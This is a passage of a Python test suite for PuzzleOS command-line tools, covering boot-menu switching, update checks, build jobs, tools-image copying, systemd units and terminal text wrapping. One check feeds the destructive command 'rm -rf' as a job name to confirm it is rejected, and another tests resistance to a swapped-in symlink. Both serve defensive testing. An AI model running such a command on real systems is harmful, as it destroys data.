    Z.save_info(s.host, {"name": "base", "ref": BASE_REF, "transport": "registry", "kept": True})
    pz = Sys(PLASMA)
    open(s.root + C.RECIPE_PATH, "w").write(PLASMA)
    s.run("pznew", "tiny", "--desktop", "tiny", "--shell", "zsh")
    s.run("pzmk", "--yes", "--tools-image", "localhost/tools:1", "--puzzle", "tiny")
    s.runner.images.add(C.IMAGE + "-tiny:current")
    return s


sk = swsys()
rc, out = sk.run("pzsw", "--puzzle", "tiny", "--keep-default")
d0 = sk.runner.deps
check("pzsw --keep-default: the new puzzle is in the boot menu, pinned, and the old default still starts first",
      rc == 0 and len(d0) == 2 and d0[0].get("booted") and d0[1]["ref"] == TINY_REF and d0[1]["pinned"] and not d0[1].get("staged")
      and "is in the boot menu now" in out, (out, d0))
check("pzsw --keep-default: it is marked kept", Z.load_info(sk.host, "tiny")["kept"])
check("pzsw --keep-default: no warning when the running system is kept", "is not kept" not in out, out)
rc, out = swsys(kept=False).run("pzsw", "--puzzle", "tiny", "--keep-default")
check("pzsw --keep-default: says that a running system nobody kept will leave the boot menu",
      rc == 0 and "sudo pzkeep NAME" in out, out)
sk2 = swsys(no_finalize=True)
rc, out = sk2.run("pzsw", "--puzzle", "tiny", "--keep-default")
check("pzsw --keep-default: if it cannot be put in the menu now it says it starts after the restart", rc == 0 and "after the next restart" in out, out)
check("pzsw --keep-default: needs a puzzle name", sk2.run("pzsw", "--keep-default")[0] == 2)
sk3 = swsys()
rc, out = sk3.run("pzsw", "--puzzle", "tiny", "--keep-default", "--json")
check("pzsw --json: clean json, bootc output is not streamed", rc == 0 and json.loads(out)["in_boot_menu"] is True and sk3.runner.streams[-1] is False, out)

def timer_calls(box):
    c = box.runner.calls
    return ([i for i, x in enumerate(c) if x[:4] == [C.SYSTEMCTL, "enable", "--now", C.TIMER]],
            [i for i, x in enumerate(c) if x[:3] == [C.OSTREE, "admin", "finalize-staged"]])


on, fin = timer_calls(sk)
check("pzsw --keep-default: no update timer is turned on", not on and len(fin) == 1, (on, fin))
sk4 = swsys()
sk4.runner.switch_rc = 1
rc, out = sk4.run("pzsw", "--puzzle", "tiny", "--keep-default")
check("pzsw: a failed switch enables no timer", rc != 0 and timer_calls(sk4) == ([], []), out)

tu = Sys(TINY)
mk(tu, "--yes", "--tools-image", "localhost/tools:1")
tu.run("pzsw")
os.makedirs(tu.root + "/etc/puzzle", exist_ok=True)
rc, out = tu.run("pzup", "--check", "--tools-image", "localhost/tools:1", "--json")
check("pzup --check --json: nothing to do", rc == 0 and json.loads(out) == {"ok": True, "needed": False, "updated": False}, out)
check("pzup: the check is remembered, not an update", Z.update_ready(tu.state()) is False and tu.state()["update_check"]["needed"] is False)
st = tu.state()
st["update_check"] = {"time": int(time.time()), "needed": True}
check("update_ready: a newer check that says yes", Z.update_ready(st))
st["update_check"]["time"] = 1
st["built"]["time"] = 5
check("update_ready: a check older than the last build says nothing", not Z.update_ready(st))
check("update_ready: no check, no claim", not Z.update_ready({}))

# jobs
check("jobs: progress goes forward with the output", [round(jobs.progress_of(t)[1], 2) for t in
      ("", "pulling x", "pulling x\nbuilding y", "building y\nSTEP 5/10: RUN", "checking the built image", "staging a")] == [0.02, 0.1, 0.3, 0.55, 0.85, 0.92])
check("jobs: a line with control characters is shown safely", jobs.progress_of("pulling\n\x1b[2Jx\x07")[2] == "?[2Jx?")
jw = Sys(PLASMA)
jw.runner.build_rc = 1
jw.run("pznew", "games", "--recipe", RF)
jw.runner.images.add("x")
jobs.start(jw.host, "games", "new", spawn=lambda n, k: None)
so = sys.stdout
sys.stdout = io.StringIO()
try:
    rcj = jobs.work(jw.host, "games", "new")
finally:
    sys.stdout = so
jd = jobs.read(jw.host, "games")
check("jobs: a failed build says so, in plain words, and changes nothing", rcj == 1 and jd["state"] == "failed" and "Nothing was changed" in jd["error"] and "build failed" in jd["error"], jd)
check("jobs: a failed new puzzle leaves no trace", not os.path.exists(jw.root + Z.pdir("games")) and C.IMAGE + "-games:next" not in jw.runner.images)
jc = Sys(TINY)
jc.run("pznew", "games", "--recipe", RF)
Z.save_info(jc.host, dict(Z.load_info(jc.host, "games"), kept=True))
jc.host.recipe_path = Z.pdir("games") + "/recipe"
old = open(jc.root + Z.pdir("games") + "/recipe").read()
store.save_recipe(jc.host, R.parse(PLASMA))
jc.host.recipe_path = None
jc.runner.build_rc = 1
jobs.start(jc.host, "games", "change", spawn=lambda n, k: None, old_recipe=old, recipe_path=Z.pdir("games") + "/recipe")
sys.stdout = io.StringIO()
try:
    rcj = jobs.work(jc.host, "games", "change")
finally:
    sys.stdout = so
check("jobs: a failed change gives the old recipe back", rcj == 1 and open(jc.root + Z.pdir("games") + "/recipe").read() == old and os.path.exists(jc.root + Z.pdir("games")))
check("jobs: a dead worker is reported as failed", (lambda: (jobs.write(jc.host, "ghost", {"name": "ghost", "kind": "update", "state": "running", "pid": 99999999}),
      setattr(jc.host, "rootless", False), jobs.all_jobs(jc.host)["ghost"]["state"], setattr(jc.host, "rootless", True))[2])() == "failed")
check("jobs: only known kinds are run", raises(lambda: PZUI.main(jc.host, ["--job", "x", "rm -rf"]), PzError, "unknown"))
check("pzui: no other arguments", raises(lambda: PZUI.main(jc.host, ["--foo"]), PzError, "no arguments"))

# a saved recipe that is not built yet
def saved_one():
    w = MSys([dep("1", BASE_REF, booted=True)])
    w.run("pzkeep", "base")
    Z.save_info(w.host, {"name": "got", "ref": C.IMAGE + "-got:current", "transport": "containers-storage", "kept": False, "own_recipe": True})
    store.write_atomic(w.root + Z.pdir("got") + "/recipe", TINY)
    return w


ju = saved_one()
out = ju.run("pzmenu")[1]
check("pzmenu: a saved recipe is listed as not built yet, with the command", "not built yet" in out and "sudo pzmk --puzzle got" in out, out)
uj = json.loads(ju.run("pzmenu", "--json")[1])
check("pzmenu --json: not built puzzles are a list of their own", uj["not_built"] == ["got"] and [x["name"] for x in uj["puzzles"]] == ["base"], uj)
store.save_json(ju.host, Z.pdir("got") + "/state.json", {"built": {"time": 1}})
out = ju.run("pzmenu")[1]
check("pzmenu: built but not switched says so", "built, not in the boot menu" in out and "sudo pzsw --puzzle got --keep-default" in out, out)
Z.save_info(ju.host, dict(Z.load_info(ju.host, "got"), kept=True))
check("pzmenu: a kept puzzle is not called unbuilt", json.loads(ju.run("pzmenu", "--json")[1])["not_built"] == [])
ju = saved_one()
ju.runner.build_rc = 1
jobs.start(ju.host, "got", "build", spawn=lambda n, k: None)
sys.stdout = io.StringIO()
try:
    rcj = jobs.work(ju.host, "got", "build")
finally:
    sys.stdout = so
check("jobs: a failed build of a saved recipe keeps the recipe", rcj == 1 and open(ju.root + Z.pdir("got") + "/recipe").read() == TINY
      and [n for n, _ in cmds.unbuilt(ju.host, Z.deployments(ju.host), Z.load_all(ju.host))] == ["got"], jobs.read(ju.host, "got"))


# a PuzzleOS tools image from before `puzzle` existed
def copy_tools(have, want):
    src, dst = tempfile.mkdtemp(dir=tmp), tempfile.mkdtemp(dir=tmp)
    for f in have:
        os.makedirs(os.path.dirname(src + f), exist_ok=True)
        open(src + f, "w").write("x")
    script = gen.TOOLS_SH.replace("cd /pz-tools", "cd " + src).replace("-C / ", "-C %s " % dst)
    r = subprocess.run(["bash", "-c", script, "x"] + want, capture_output=True, text=True)
    return r.returncode, [f for f in want if os.path.exists(dst + f)], r.stderr


both = ["/usr/bin/pzmk", "/usr/bin/puzzle"]
check("tools: an image with puzzle gives both", copy_tools(both, both)[:2] == (0, both), copy_tools(both, both))
check("tools: an image without puzzle does not break the build", copy_tools(both[:1], both)[:2] == (0, both[:1]), copy_tools(both[:1], both))
check("tools: any other missing tool still stops it", copy_tools(both[1:], both)[0] == 1)
old_image = [p for p in C.TOOLS if "unstick" not in p and p != "/usr/bin/puzzle"]
r_old = copy_tools(old_image, list(C.TOOLS))
check("tools: an image from before Unstick builds, with none of its files", r_old[:2] == (0, old_image), r_old[2])
old_image = [p for p in C.TOOLS if "winopen" not in p and not p.endswith(("/mimeapps.list", "/wine.conf"))]
r_old = copy_tools(old_image, list(C.TOOLS))
check("tools: an image from before the Windows question builds, with none of its files", len(C.TOOLS) - len(old_image) == 4 and r_old[:2] == (0, old_image), r_old[2])
old_image = [p for p in C.TOOLS if "grub-boot-success" not in p]
r_old = copy_tools(old_image, list(C.TOOLS))
check("tools: an image from before the boot timer switch builds", r_old[:2] == (0, old_image), r_old[2])
src, dst = tempfile.mkdtemp(dir=tmp), tempfile.mkdtemp(dir=tmp)
own = "/usr/lib/puzzle/pz/pzlib/consts.py"
for f in [p for p in C.TOOLS if p != "/usr/lib/puzzle"] + [own]:
    os.makedirs(os.path.dirname(src + f), exist_ok=True)
    open(src + f, "w").write(open(SF + own).read() if f == own else "x")
script = gen.TOOLS_SH.replace("cd /pz-tools", "cd " + src).replace("-C / ", "-C %s " % dst)
r_new = subprocess.run(["bash", "-c", script, "x", "/usr/bin/flpkg", "/usr/bin/gone-in-the-new-version"], capture_output=True, text=True)
check("tools: the new image's own list counts, not the one of the system that builds", r_new.returncode == 0 and
      not [p for p in C.TOOLS if not os.path.lexists(dst + p)], r_new.stderr)

# files of the screens
for c in ("pznew", "pzui"):
    t = open(os.path.join(SF, "usr/bin", c)).read()
    check("launcher %s: python3 -I, test library path only for non-root" % c, t.startswith("#!/usr/bin/python3 -I\n") and 'os.geteuid() != 0 and os.environ.get("PZ_LIB")' in t
          and 'cli.main("%s")' % c in t and os.access(os.path.join(SF, "usr/bin", c), os.X_OK))
SD = os.path.join(SF, "usr/lib/systemd/system")
mt, ms = open(SD + "/puzzle-menu.target").read(), open(SD + "/puzzle-menu.service").read()
check("unit puzzle-menu.target: needs multi-user (network, tty), no graphical session", "Requires=multi-user.target" in mt and "graphical" not in mt and "Wants=puzzle-menu.service" in mt)
check("unit puzzle-menu.service: owns tty1 and asks for a login", "Conflicts=getty@tty1.service" in ms and "TTYPath=/dev/tty1" in ms and "ExecStart=/usr/lib/puzzle/menu-login" in ms
      and "WantedBy=puzzle-menu.target" in ms and "network-online.target" in ms)
ml = open(os.path.join(SF, "usr/lib/puzzle/menu-login")).read()
check("menu-login: PAM, wheel only, never root, restarts afterwards", 'pam_authenticate' in ml and '"wheel"' in ml and "p.pw_uid != 0" in ml and "reboot" in ml and ml.startswith("#!/usr/bin/python3 -I"))
subprocess.run([sys.executable, "-c", "import ast,sys;ast.parse(open(sys.argv[1]).read())", os.path.join(SF, "usr/lib/puzzle/menu-login")], check=True)
de = open(os.path.join(SF, "usr/share/applications/puzzles.desktop")).read()
check("desktop entry Puzzles: opens pzui in kitty, icon puzzleos", "Name=Puzzles" in de and "Exec=kitty --title Puzzles /usr/bin/pzui" in de and "Icon=puzzleos\n" in de
      and os.path.exists(os.path.join(SF, "usr/share/icons/hicolor/scalable/apps/puzzleos.svg")))
check("every new file of the screens is in the tools list", all(p in C.TOOLS for p in ("/usr/bin/pznew", "/usr/bin/pzui", "/usr/lib/systemd/system/puzzle-menu.target",
      "/usr/lib/systemd/system/puzzle-menu.service", "/usr/share/applications/puzzles.desktop", "/usr/lib/puzzle")))

# ---- files of the feature
for c in ("pzkeep", "pzmenu", "pzdrop", "pzsync"):
    t = open(os.path.join(SF, "usr/bin", c)).read()
    check("launcher %s: python3 -I, test library path only for non-root" % c, t.startswith("#!/usr/bin/python3 -I\n") and 'os.geteuid() != 0 and os.environ.get("PZ_LIB")' in t
          and 'cli.main("%s")' % c in t and os.access(os.path.join(SF, "usr/bin", c), os.X_OK))
check("pzkeep without root exits 3 (real process)", subprocess.run([sys.executable, "-I", os.path.join(SF, "usr/bin/pzkeep"), "x"], capture_output=True, text=True,
      env={"PZ_LIB": LIB, "PATH": "/usr/bin"}).returncode in (3, 1) if os.geteuid() != 0 else True)
SD = os.path.join(SF, "usr/lib/systemd/system")
sy = open(SD + "/puzzle-sync.service").read()
check("unit puzzle-sync.service: before logins, saves at shutdown", "ExecStart=/usr/bin/pzsync\n" in sy and "ExecStop=/usr/bin/pzsync --save" in sy
      and "Before=systemd-user-sessions.service ostree-finalize-staged.service" in sy and "RemainAfterExit=yes" in sy and "DefaultDependencies=no" in sy and "Conflicts=shutdown.target" in sy)
check("unit puzzle-sync.path: watches /etc and runs the quick save", "PathChanged=/etc\n" in open(SD + "/puzzle-sync.path").read()
      and "Unit=puzzle-sync-save.service" in open(SD + "/puzzle-sync.path").read() and "ExecStart=/usr/bin/pzsync --save --quick" in open(SD + "/puzzle-sync-save.service").read())
for u in ("puzzle-sync.service", "puzzle-sync.path"):
    check("unit %s is enabled by a link in the image" % u, os.readlink(SD + "/multi-user.target.wants/" + u) == "../" + u)
check("every new file is in the tools list for other bases", all(p in C.TOOLS for p in ("/usr/bin/pzkeep", "/usr/bin/pzmenu", "/usr/bin/pzdrop", "/usr/bin/pzsync",
      "/usr/lib/systemd/system/puzzle-sync.service", "/usr/lib/systemd/system/puzzle-sync.path", "/usr/lib/systemd/system/puzzle-sync-save.service")))

# the console ISO: the build must go to a disk, not to memory
def live_sys(fs):
    sl = Sys(TINY)
    os.makedirs(sl.root + "/etc/puzzle", exist_ok=True)
    open(sl.root + "/etc/puzzle/live", "w").write("console\n")
    sl.runner.findmnt_fs = fs
    return sl


for what, fs in (("is not a mount point", None), ("is in memory (tmpfs)", "tmpfs"), ("is an overlay", "overlay")):
    sl = live_sys(fs)
    rc, out = sl.run("pzmk", "--yes", "--tools-image", "localhost/tools:1")
    check("pzmk on the console refuses when /var/lib/containers %s" % what, rc == 1 and "error[I0118]" in out and not sl.runner.sub("pull") and not sl.runner.sub("build"), out)
sl = live_sys("btrfs")
rc, out = sl.run("pzmk", "--yes", "--tools-image", "localhost/tools:1")
check("pzmk on the console builds when /var/lib/containers is a btrfs mount", rc == 0 and "passed its checks" in out, out)
check("pzmk on the console makes the temporary directory on that disk", os.path.isdir(sl.root + "/var/lib/containers/pz-tmp"))
sl = live_sys("tmpfs")
rc, out = sl.run("pzmk", "--plan")
check("pzmk --plan on the console needs no disk", rc == 0 and "plan:" in out, out)
sn = Sys(TINY)
sn.runner.findmnt_fs = "tmpfs"
check("pzmk on an installed system does not look at the storage mount", sn.run("pzmk", "--yes", "--tools-image", "localhost/tools:1")[0] == 0)
check("the real runner gives podman a temporary directory on the disk, on the console only",
      H.RealRunner(tmpdir="/var/lib/containers/pz-tmp").env()["TMPDIR"] == "/var/lib/containers/pz-tmp" and "TMPDIR" not in H.RealRunner().env())
pi = Sys(None, interactive=True, answers="8\n\n\n")
rc, out = pi.run("pzinit")
check("pzinit: the extras list leaves out the internal pieces", rc == 0 and "lean" not in out.split("extra pieces:")[1] and "xlogin" not in out.split("extra pieces:")[1], out)

from pzlib import tui as TUI, ui as UIM  # noqa: E402


class Win:
    def __init__(self):
        self.lines = []

    def addstr(self, y, x, s, *a):
        self.lines.append(s)


def paged(width, lines):
    u, win = TUI.UI.__new__(TUI.UI), Win()
    u.frame = lambda title, footer: (win, 22, width)
    u.scr = type("S", (), {"refresh": lambda self: None})()
    u.key = lambda: 10
    u.pager("t", lines)
    return "".join(win.lines)


check("screens: a narrow window wraps the text to be read, nothing is cut off", paged(40, ["abcdefghij" * 7] * 3) == "abcdefghij" * 21)


class Asked:
    def __init__(self, path):
        self.path, self.told = path, []

    def text(self, *a, **kw):
        return self.path

    def message(self, title, text, *a, **kw):
        self.told.append(title)


ex = Sys(PLASMA)
app = UIM.App.__new__(UIM.App)
app.ui, app.host, app.user = Asked("/out.recipe"), ex.host, ""
app.recipe_source = lambda row: None
real_chown, by_path = os.chown, []
os.chown = lambda p, *a, **kw: by_path.append(p) if kw.get("follow_symlinks", True) else None
app.user = "root"
app.export("x", {"name": "x"})
os.chown = real_chown
check("screens: export hands the file over without following a link swapped in under its name",
      not by_path and open(ex.root + "/out.recipe").read() == PLASMA and app.ui.told == ["Saved"], (by_path, app.ui.told))

shutil.rmtree(tmp, ignore_errors=True)
from pzlib import jobs as JB  # noqa: E402
m = JB.Meter()
m.show("pulling a/b:c (x)\n", 1000)
r1 = m.show("pulling a/b:c (x)\n", 1000 + 1800000000)
check("progress: a download shows how much has arrived", r1[1] == "part 1: 1.8 of about 3.6 GB" and 0.09 < r1[0] < 0.10, r1)
r2 = m.show("pulling a/b:c (x)\npulling d/e:f (x)\n", 4000000000)
check("progress: the second part starts at zero and the bar never goes back", r2[1].startswith("part 2: 0.0") and r2[0] > r1[0], r2)


def storage(mounted, layers=()):
    d = tempfile.mkdtemp(prefix="pz-test-")
    run, st = d + "/run", d + "/containers/storage"
    for p in (run + "/overlay", st + "/overlay/l", *(st + "/overlay/" + x for x in layers)):
        os.makedirs(p)
    marks = (run + "/overlay/overlay-false", st + "/overlay/.has-mount-program")
    for p in marks:
        open(p, "w").close()
    old, H.os.path.ismount = H.os.path.ismount, lambda p: mounted and p == d + "/containers"
    try:
        H.forget_slow_storage(run, st)
    finally:
        H.os.path.ismount = old
    left = [os.path.exists(p) for p in marks]
    shutil.rmtree(d)
    return left


check("storage: what podman remembered before the disk was there is forgotten", storage(True) == [False, False])
check("storage: with layers on the disk nothing is touched", storage(True, ("0abc",)) == [True, True])
check("storage: without a disk nothing is touched", storage(False) == [True, True])

class Tty(io.StringIO):
    def isatty(self):
        return True


LONG = ("pzdd: /etc/fstab: UUID=11111111-2222-3333-4444-555555555555 /var/lib/containers btrfs "
        "subvol=containers,compress=zstd:1 0 0")
QUOTED = "there is no room for another system here and nothing at all was changed: run 'sudo pzdrop NAME' first"
pipe, tty = io.StringIO(), Tty()
for out in (pipe, tty):
    H.Host(out=out, is_root=False).say(LONG + "\n" + QUOTED)
check("wrap: a pipe gets the text as it is", pipe.getvalue() == LONG + "\n" + QUOTED + "\n")
check("wrap: a terminal gets at most 80 columns", max(map(len, tty.getvalue().split("\n"))) <= 80, tty.getvalue())
check("wrap: only spaces become line breaks", tty.getvalue().split() == pipe.getvalue().split())
check("wrap: a quoted command stays on one line", "'sudo pzdrop NAME'" in tty.getvalue(), tty.getvalue())
shown = "  | " + "x " * 60
check("wrap: a file that is shown and JSON stay as they are", fit(shown, Tty()) == shown and
      fit('{"a": "' + "y " * 60 + '"}', Tty()).count("\n") == 0)
cmd = fit("pzdd:   efibootmgr --create --disk /dev/nvme0n1 --part 1 --loader '\\EFI\\fedora\\shimx64.efi' --label PuzzleOS",
          Tty(), True).split("\n")
check("wrap: a broken command ends its lines with a backslash", len(cmd) == 2 and cmd[0].endswith(" \\") and len(cmd[0]) <= 80, cmd)

# the channel under a Plasma system of your own (somebody on the NVIDIA version must not lose the driver)
import types as _t
from pzlib import build as _B, consts as _C
_N = _C.OFFICIAL.rsplit(":", 1)[0]


def _host(ref, transport="registry"):
    return _t.SimpleNamespace(run=lambda *a, **k: _t.SimpleNamespace(rc=0, out=json.dumps({"spec": {"image": {"image": ref, "transport": transport}}}), err=""))


_own = _host("localhost/puzzleos-custom:current", "containers-storage")
_lock = {"base": {"ref": _N + ":nvidia-testing"}}
check("channel: followed when the first build is made", _B.follow(_host(_N + ":nvidia-testing"), None) == _N + ":nvidia-testing")
check("channel: and remembered by later builds", _B.follow(_own, _lock) == _N + ":nvidia-testing")
check("channel: a tag that never moves, latest and strangers are not",
      [_B.follow(_host(r), None) for r in (_N + ":testing-987ac0c", _C.OFFICIAL, "ghcr.io/other/puzzleos:nvidia")] == [None] * 3)
_pl = _t.SimpleNamespace(base=_C.BASE_PUZZLEOS, base_ref=_C.OFFICIAL)
check("channel: only for Plasma", _B.pull_refs(_pl, None, _N + ":nvidia")["base"] == _N + ":nvidia" and _B.pull_refs(_pl, None, None)["base"] == _C.OFFICIAL
      and _B.pull_refs(_t.SimpleNamespace(base=_C.BASE_UBLUE, base_ref=_C.UBLUE_BASE), None, _N + ":nvidia")["base"] == _C.UBLUE_BASE)

print("\n%d passed, %d failed" % (passes, len(fails)))
if fails:
    print("FAILED: " + "; ".join(fails))
sys.exit(1 if fails else 0)
